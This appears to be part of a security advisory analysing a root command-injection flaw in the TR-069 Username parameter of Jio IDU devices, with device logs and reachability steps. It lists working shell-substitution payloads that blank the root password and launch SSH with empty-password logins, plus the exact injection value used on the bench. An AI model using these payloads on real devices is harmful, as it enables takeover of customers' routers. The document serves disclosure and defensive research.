# 02 — `ManagementServer.Username` Injection: Source-Level Sink Analysis

## 1. The RPC

TR-069 defines `SetParameterValues` as the ACS's mechanism to write device parameters. The Jio IDU agent (both 6J11 and 6J01) maps one such parameter — `Device.ManagementServer.Username`, the CWMP ConnectionRequest credential — to a persistence routine that rewrites the agent's state file.

## 2. The sink

`/sbin/cwmpc`, `ManagementServer.c:86` (`setManagementServer_Username`). Captured live from the device log, verbatim:

```
rpcUtils.c :1732: ParameterPathName=Device.ManagementServer.Username value=$(touch /tmp/TR069_ONLY_VIA_CWMP)
ManagementServer.c :86:  setManagementServer_Username cmd  =
    sed -i "s/<acsUser>x</<acsUser>$(touch /tmp/TR069_ONLY_VIA_CWMP)</g" /etc/cpestate-default.xml;sync ,cmd_result =
```

The parameter value is interpolated into a `sed` expression executed via the shell as **root**. The value crosses **no validation of any kind** between the SOAP envelope and the command line.

## 3. Why substitution executes

The command string is passed to `/bin/sh`. Shell tokenization recognizes `$(` … `)` as command substitution **before** the surrounding command (`sed`) ever runs — the embedded command executes during parsing, and its output replaces the substitution in the `sed` expression. Demonstrated constructs, all executed as root on the bench unit:

| Payload form | Behavior |
| :--- | :--- |
| `$(touch /tmp/M)` | marker created |
| `$(passwd -d root)` | `/etc/shadow` root entry emptied (`root::…`) |
| `$(dropbear -B)` | SSH daemon spawned with blank-password logins allowed |
| `$(cmd1;cmd2)` | **multi-command chain inside a single substitution** — both execute |

Note the contrast with the WebUI sink (SECADV-2026-JIDU-001): the CWMP channel applies **no password policy** — spaces, quotes, and pipes all arrive intact in the SOAP body. The only constraints on this channel are SOAP/XML well-formedness.

## 4. Reachability preconditions

1. A completed TLS session with the agent as its ACS (see doc 03 for how the pinning gate falls).
2. The session must be the active CWMP session — the agent processes `SetParameterValues` during the session established after its `Inform`.

On the bench, the full sequence within one keep-alive TLS connection was:

```
HTTP 200  cwmp:InformResponse
HTTP 200  cwmp:SetParameterValues (Username = <value>)     ← executes the sink
HTTP 200  cwmp:SetParameterValues (Username = <value>)     ← second injection
HTTP 204  Connection: close
```

Each response requires exact `Content-Length` framing; the agent's HTTP parser rejects mangled envelopes.

## 5. Attribution methodology (why the marker matters)

Because any bench reproduction necessarily uses *some* privileged channel to construct the lab (DNS, certificates, agent restart), an auditor could argue the observed effects came from that channel. The reproduction therefore embedded the marker into the same substitution as the real effect:

```
value = $(passwd -d root;touch /tmp/TR069_ONLY_VIA_CWMP)
```

`/tmp/TR069_ONLY_VIA_CWMP` — mtime `18:52`, matching the second `cwmpc` logged the SPV at `18:52:59` — is creatable by **no other channel** in the test. The shadow change alone would have been ambiguous; the marker is not.
